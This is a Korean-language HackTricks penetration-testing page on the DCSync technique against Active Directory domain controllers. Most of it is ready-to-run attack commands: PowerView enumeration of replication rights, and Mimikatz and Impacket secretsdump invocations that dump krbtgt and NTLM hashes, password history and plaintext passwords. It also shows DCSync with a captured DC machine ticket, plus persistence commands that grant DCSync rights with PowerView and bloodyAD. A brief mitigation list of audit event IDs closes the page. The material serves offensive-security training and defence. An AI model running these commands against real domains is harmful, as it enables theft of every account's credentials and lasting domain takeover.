# DCSync

{{#include ../../banners/hacktricks-training.md}}

## DCSync

**DCSync** 권한은 도메인 자체에 대해 다음 권한을 보유하고 있음을 의미합니다: **DS-Replication-Get-Changes**, **Replicating Directory Changes All** 및 **Replicating Directory Changes In Filtered Set**.<sup>[[3]](#references)</sup>

**DCSync 관련 중요 참고 사항:**

- **DCSync 공격은 도메인 컨트롤러의 동작을 모방해 디렉터리 복제 서비스 원격 프로토콜(MS-DRSR)을 사용하여 다른 도메인 컨트롤러에 정보 복제를 요청합니다.** MS-DRSR은 Active Directory의 유효하고 필수적인 기능이므로 끄거나 비활성화할 수 없습니다.
- 기본적으로 **도메인 관리자, 엔터프라이즈 관리자, 관리자 및 도메인 컨트롤러** 그룹에만 필요한 권한이 있습니다.
- 실제로 **완전한 DCSync**를 수행하려면 도메인 명명 컨텍스트에 **`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`** 권한이 필요합니다. `DS-Replication-Get-Changes-In-Filtered-Set` 권한도 흔히 이 권한들과 함께 위임되지만, 단독으로는 완전한 krbtgt 덤프보다 **기밀 / RODC 필터링 특성** (예: 기존 LAPS 스타일 암호)을 동기화하는 데 더 관련이 있습니다.<sup>[[2]](#references)</sup>
- 계정 암호가 되돌릴 수 있는 암호화를 사용해 저장되어 있다면, Mimikatz에서 암호를 평문으로 반환하는 옵션을 사용할 수 있습니다.

### <span class="translation-source-anchor" id="enumeration"></span>열거

`powerview`를 사용하여 이러한 권한을 가진 계정을 확인하세요:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

DCSync 권한이 있는 **기본값이 아닌 보안 주체**에 초점을 맞추려면 기본 제공 복제 가능 그룹을 제외하고 예상치 못한 권한 부여 대상만 검토하세요:

```powershell
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### <span class="translation-source-anchor" id="exploit-locally"></span>로컬에서 악용

```bash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
```

### <span class="translation-source-anchor" id="exploit-remotely"></span>원격으로 악용

```bash
secretsdump.py -just-dc <user>:<password>@<ipaddress> -outputfile dcsync_hashes
[-just-dc-user <USERNAME>] #To get only of that user
[-ldapfilter '(adminCount=1)'] #Or scope the dump to objects matching an LDAP filter
[-just-dc-ntlm] #Only NTLM material, faster/cleaner when you don't need Kerberos keys
[-pwd-last-set] #To see when each account's password was last changed
[-user-status] #Show if the account is enabled/disabled while dumping
[-history] #To dump password history, may be helpful for offline password cracking
```

실용적인 범위 지정 예시:<sup>[[1]](#references)</sup>

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

### <span class="translation-source-anchor" id="dcsync-using-a-captured-dc-machine-tgt-ccache"></span>캡처한 DC 컴퓨터 TGT(ccache)를 사용한 DCSync

도메인 컨트롤러의 서비스를 검토할 때는 로컬 서비스 ID와 네트워크 ID를 구분해야 합니다. [Microsoft 문서에 따르면](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/configure-windows-service-accounts-and-permissions) SQL Server 가상 계정(`NT SERVICE\...`)은 호스트 컴퓨터 계정으로 네트워크 리소스에 액세스합니다. 도메인 컨트롤러에서는 이로 인해 DC 컴퓨터 계정이 복제 권한 검토와 관련될 수 있지만, 서비스에 접근할 수 있다는 사실만으로 내보낼 수 있는 컴퓨터 TGT 또는 사용 가능한 DCSync 인증 정보가 확보되는 것은 아닙니다. 이를 가능한 경로로 간주하기 전에 실제 서비스 ID, 아웃바운드 인증 컨텍스트, 사용 가능한 티켓 또는 자격 증명, 그리고 유효 복제 권한을 확인하세요.

제약 없는 위임의 내보내기 모드 시나리오에서는 도메인 컨트롤러 컴퓨터 TGT(예: `DC1$@DOMAIN`, 대상 `krbtgt@DOMAIN`)를 캡처할 수 있습니다. 그런 다음 해당 ccache를 사용해 DC로 인증하고 암호 없이 DCSync를 수행할 수 있습니다.<sup>[[5]](#references)</sup>

```bash
# Generate a krb5.conf for the realm (helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# netexec helper using KRB5CCNAME
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Or Impacket with Kerberos from ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

운영 참고 사항:

- **Impacket의 Kerberos 경로는 DRSUAPI 호출 전에 먼저 SMB에 접근합니다.** 환경에서 **SPN 대상 이름 유효성 검사**를 적용하면 전체 덤프가 `Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user` 오류와 함께 실패할 수 있습니다.
- 이 경우 먼저 대상 DC의 **`cifs/<dc>`** 서비스 티켓을 요청하거나, 당장 필요한 계정에 대해 **`-just-dc-user`** 를 사용하세요.
- 복제 권한이 낮은 경우에도 LDAP/DirSync 방식의 동기화를 통해 전체 krbtgt 복제 없이 **기밀** 또는 **RODC 필터링** 특성(예: 레거시 `ms-Mcs-AdmPwd`)이 노출될 수 있습니다.<sup>[[2]](#references)</sup>

`-just-dc`는 파일 3개를 생성합니다:

- 하나는 **NTLM 해시**가 들어 있습니다
- 하나는 **Kerberos 키**가 들어 있습니다
- 하나는 NTDS에서 가져온 평문 암호로, [**가역 암호화**](https://docs.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/store-passwords-using-reversible-encryption)가 설정된 계정의 암호입니다. 가역 암호화가 설정된 사용자는 다음을 통해 찾을 수 있습니다

  ```bash
  Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol
  ```

### <span class="translation-source-anchor" id="persistence"></span>지속성

도메인 관리자라면 PowerView를 사용해 모든 사용자에게 이러한 권한을 부여할 수 있습니다:<sup>[[3]](#references)</sup>

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

Linux 운영자도 `bloodyAD`를 사용해 동일한 작업을 할 수 있습니다:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

그런 다음 출력에서 해당 권한 3개를 찾아 **사용자에게 제대로 할당되었는지 확인**할 수 있습니다("ObjectType" 필드에서 권한 이름을 확인할 수 있어야 합니다):

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

### <span class="translation-source-anchor" id="mitigation"></span>완화

- 보안 이벤트 ID 4662(개체에 대한 감사 정책을 사용하도록 설정해야 함) – 개체에서 작업을 수행했습니다<sup>[[4]](#references)</sup>
- 보안 이벤트 ID 5136(개체에 대한 감사 정책을 사용하도록 설정해야 함) – 디렉터리 서비스 개체가 수정되었습니다
- 보안 이벤트 ID 4670(개체에 대한 감사 정책을 사용하도록 설정해야 함) – 개체에 대한 권한이 변경되었습니다
- AD ACL Scanner - ACL 보고서를 만들고 비교합니다. [https://github.com/canix1/ADACLScanner](https://github.com/canix1/ADACLScanner)

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Impacket 변경 기록](https://github.com/fortra/impacket/blob/master/ChangeLog.md)
- [2] [DirSync: Get-Changes 및 Get-Changes-In-Filtered-Set 복제 권한 활용](https://simondotsh.com/infosec/2022/07/11/dirsync.html)
- [3] [DCSync: 도메인 컨트롤러에서 암호 해시 덤프하기](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync)
- [4] [DCSync](https://yojimbosecurity.ninja/dcsync/)
- [5] [HTB: Delegate — SYSVOL 자격 증명 → 표적 Kerberoast → 무제약 위임 → DCSync로 DA 권한 획득](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)

{{#include ../../banners/hacktricks-training.md}}
